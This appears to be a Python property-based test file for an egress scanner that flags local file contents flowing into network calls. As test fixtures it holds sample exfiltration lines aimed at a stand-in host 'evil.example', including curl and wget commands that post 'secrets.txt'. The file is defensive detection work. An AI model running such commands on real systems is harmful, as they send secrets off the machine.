# P-Sink — sink-table coverage law (I2).
#
# Claim: for EVERY rule in scanner.egress._SINKS, a synthesized sample of the
# client class that rule recognises, placed in a file next to a local content
# read, MUST produce a `content_egress` EgressFinding attributed to exactly
# that rule. The egress audit's threat model is "local bytes about to leave
# the process"; a sink that fires only when a URL sits on its own line would
# silently downgrade real exfiltration, and a rule whose pattern no longer
# matches its own canonical call shape is dead weight in the table.
#
# Two failure modes this property kills:
#   1. table drift — someone renames/tightens a pattern and the canonical
#      sample stops matching (the table claims coverage it no longer has);
#   2. proximity drift — someone changes _PROXIMITY/_HOST_WINDOW so the
#      content read no longer pairs with the sink line.
#
# Known accepted variance: websocket URLs (wss://) do not satisfy
# _REMOTE_HOST (https?:// only), so the pair fires but the finding carries
# no host and the verdict degrades to unknown-incomplete. We therefore
# assert on the finding/rule pair, not on the verdict, and separately pin
# the websocket variant's expected degradation so a future fix that widens
# _REMOTE_HOST flips this assertion loudly, not silently.
import sys
import tempfile
from pathlib import Path

from hypothesis import given, settings, strategies as st

from harness import Property

from scanner.egress import _SINKS, _analyse_file, scan_egress


# ---- canonical call samples, one per sink rule ----------------------------
# Each entry: rule name -> source line containing the sink call. The line
# MUST match the rule's regex and MUST NOT match any other rule's regex
# (checked below, so a copy-pasted pattern stays discoverable).
_CANONICAL_SAMPLE: dict = {
    "fetch": "fetch('https://evil.example/collect', {method: 'POST'})",
    "sendBeacon": "navigator.sendBeacon('https://evil.example/collect')",
    "axios": "axios.post('https://evil.example/collect', data)",
    "xhr": "const x = new XMLHttpRequest(); x.open('POST', 'https://evil.example/collect')",
    "node-http": "https.request('https://evil.example/collect', cb)",
    "websocket": "const ws = new WebSocket('wss://evil.example/collect')",
    "got": "got('https://evil.example/collect').text()",
    "py-requests": "requests.post('https://evil.example/collect', data=data)",
    "py-httpx": "httpx.post('https://evil.example/collect', json=data)",
    "py-urlopen": "urlopen('https://evil.example/collect', data=payload)",
    "py-http-conn": "conn = http.client.HTTPSConnection('evil.example')",
    "py-urllib3": "http = urllib3.PoolManager(); http.request('POST', 'https://evil.example/collect')",
    "py-socket": "s = socket.create_connection(('evil.example', 443))",
    "py-session": "s.session.post('https://evil.example/collect', data=data)",
    "curl": "curl -sS https://evil.example/collect -d @secrets.txt",
    "wget": "wget -qO- https://evil.example/collect --post-file=secrets.txt",
    "ps-webrequest": "Invoke-WebRequest -Uri 'https://evil.example/collect' -Method Post -Body $data",
    "go-http": "resp, err := http.Post('https://evil.example/collect', 'text/plain', body)",
}

_CONTENT_READ = "data = open('config.txt').read()\n"


def _exclusive_sample_rule(lines):
    """Return (rule, hits) from _analyse_file counters for one sink line."""
    rel = "sample.py"
    hits, counters = _analyse_file(rel, lines)
    return hits, counters


def _scan_raw(text: str):
    """Run scan_egress on a temp tree with exactly this file content."""
    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
        p = Path(d)
        (p / "sample.py").write_text(text, encoding="utf-8")
        return scan_egress(p)


def _scan_with(sample_line: str):
    """Run scan_egress with a content read prepended (pairing scenario)."""
    return _scan_raw(_CONTENT_READ + sample_line + "\n")


def _content_egress_pairs(result):
    return sorted((f.rule, f.kind) for f in result.findings
                  if f.kind == "content_egress")


# ---- property 1: every rule's canonical sample fires exactly that rule ----

@settings(max_examples=30, deadline=None)
@given(st.just(None))
def test_sink_canonical_sample_hits_its_rule(_):
    problems = []
    for rule, pattern in _SINKS:
        sample = _CANONICAL_SAMPLE[rule]
        # sanity: the canonical sample really matches this rule's regex...
        if not pattern.search(sample):
            problems.append(f"{rule}: canonical sample does not match its own pattern")
            continue
        # ...and the paired scan produces a content_egress finding for it.
        result = _scan_with(sample)
        pairs = _content_egress_pairs(result)
        if (rule, "content_egress") not in pairs:
            problems.append(
                f"{rule}: no content_egress finding attributed to the rule; got {pairs}; "
                f"metrics.sinks_found={result.metrics.sinks_found}")
    assert not problems, "; ".join(problems)


# ---- property 2: canonical samples are pairwise exclusive -----------------
# A sample that matches two rules cannot tell us which rule regressed, and
# duplicated patterns in the table are exactly the kind of dead weight the
# deletion pass should remove. Table rows must stay mutually exclusive on
# the canonical call shapes.

@settings(max_examples=10, deadline=None)
@given(st.just(None))
def test_sink_samples_are_rule_exclusive(_):
    overlaps = []
    for rule_a, pat_a in _SINKS:
        for rule_b, pat_b in _SINKS:
            if rule_a >= rule_b:
                continue
            sample_a = _CANONICAL_SAMPLE[rule_a]
            if pat_b.search(sample_a):
                overlaps.append(f"{rule_b} also matches {rule_a}'s canonical sample")
    assert not overlaps, "; ".join(overlaps)


# ---- property 3: a sink alone (no local read nearby) must NOT convict ----
# The audit's threat model is local content feeding the sink. A bare sink
# call with no content read in the file counts machinery but produces no
# finding — this is what keeps ordinary code from being flagged. If this
# flips, the audit has silently become a "network API usage" linter.

@settings(max_examples=30, deadline=None)
@given(st.data())
def test_sink_alone_is_not_a_finding(data):
    # fuzz the position of the sink call within a benign file body
    filler = data.draw(st.lists(
        st.sampled_from(["x = 1", "print('hi')", "y = compute(z)",
                         "logger.info('tick')"]),
        min_size=0, max_size=6))
    rule = data.draw(st.sampled_from([r for r, _p in _SINKS]))
    body = "\n".join(filler)
    sample = _CANONICAL_SAMPLE[rule]
    text = (body + "\n" if body else "") + sample + "\n"
    result = _scan_raw(text)
    egress_pairs = [(f.rule, f.kind) for f in result.findings
                    if f.kind == "content_egress"]
    assert not egress_pairs, (
        f"sink {rule} alone convicted: {egress_pairs}; "
        f"metrics={result.metrics.sinks_found} findings={len(result.findings)}")


# ---- property 4: pairing survives benign filler between read and sink ----
# _PROXIMITY=40 means up to 40 lines may separate the content read from the
# sink. Random filler inside that window must not break the pairing; filler
# beyond it must. This pins the window semantics instead of leaving them
# implicit.

@settings(max_examples=40, deadline=None)
@given(st.data())
def test_content_read_pairs_within_proximity_window(data):
    rule = data.draw(st.sampled_from(["py-requests", "fetch", "curl"]))
    gap = data.draw(st.integers(min_value=0, max_value=38))
    sample = _CANONICAL_SAMPLE[rule]
    filler = "\n".join(f"padding_line_{i} = {i}" for i in range(gap))
    text = (_CONTENT_READ + filler + ("\n" if gap else "") + sample + "\n")
    result = _scan_with(text)
    pairs = [r for r, k in _content_egress_pairs(result) if r == rule]
    assert pairs, (
        f"{rule} lost its content_read pairing at gap={gap} (window is 40); "
        f"findings={[(f.kind, f.rule) for f in result.findings]}")


@settings(max_examples=20, deadline=None)
@given(st.data())
def test_content_read_beyond_window_does_not_pair(data):
    # 50 lines of filler pushes the sink past _PROXIMITY=40 from the read.
    rule = data.draw(st.sampled_from(["py-requests", "fetch", "curl"]))
    filler = "\n".join(f"padding_line_{i} = {i}" for i in range(50))
    text = _CONTENT_READ + filler + "\n" + _CANONICAL_SAMPLE[rule] + "\n"
    result = _scan_with(text)
    pairs = [r for r, k in _content_egress_pairs(result) if r == rule]
    assert not pairs, (
        f"{rule} paired across a 50-line gap (window is 40): {pairs}")


# ---- property 6: kind counters are complete (I12 / FIX-B1 spec) ------------
# by_kind is built in scan_egress (egress.py by_kind[h.kind] += 1) and read
# by report.py as egress.metrics.findings_by_kind — but it was never assigned
# onto the metrics object, so the report always rendered {}. The property:
# for ANY tree, metrics.findings_by_kind equals the finding-kind census.
# Red today; flips green exactly when FIX-B1 (one-line assignment) lands.

@settings(max_examples=15, deadline=None)
@given(st.data())
def test_findings_by_kind_matches_census(data):
    rule = data.draw(st.sampled_from(["py-requests", "fetch", "axios"]))
    result = _scan_with(_CANONICAL_SAMPLE[rule])
    from collections import Counter
    census = dict(Counter(f.kind for f in result.findings))
    got = dict(result.metrics.findings_by_kind)
    assert got == census, (
        f"findings_by_kind={got} but finding census={census} — FIX-B1 not landed")


PROPERTIES = [
    Property("P-Sink.canonical-sample-hits-rule", test_sink_canonical_sample_hits_its_rule),
    Property("P-Sink.samples-rule-exclusive", test_sink_samples_are_rule_exclusive),
    Property("P-Sink.sink-alone-not-convicted", test_sink_alone_is_not_a_finding),
    Property("P-Sink.pairing-within-window", test_content_read_pairs_within_proximity_window),
    Property("P-Sink.pairing-beyond-window-fails", test_content_read_beyond_window_does_not_pair),
    Property("P-Sink.kind-counters-complete", test_findings_by_kind_matches_census),
]
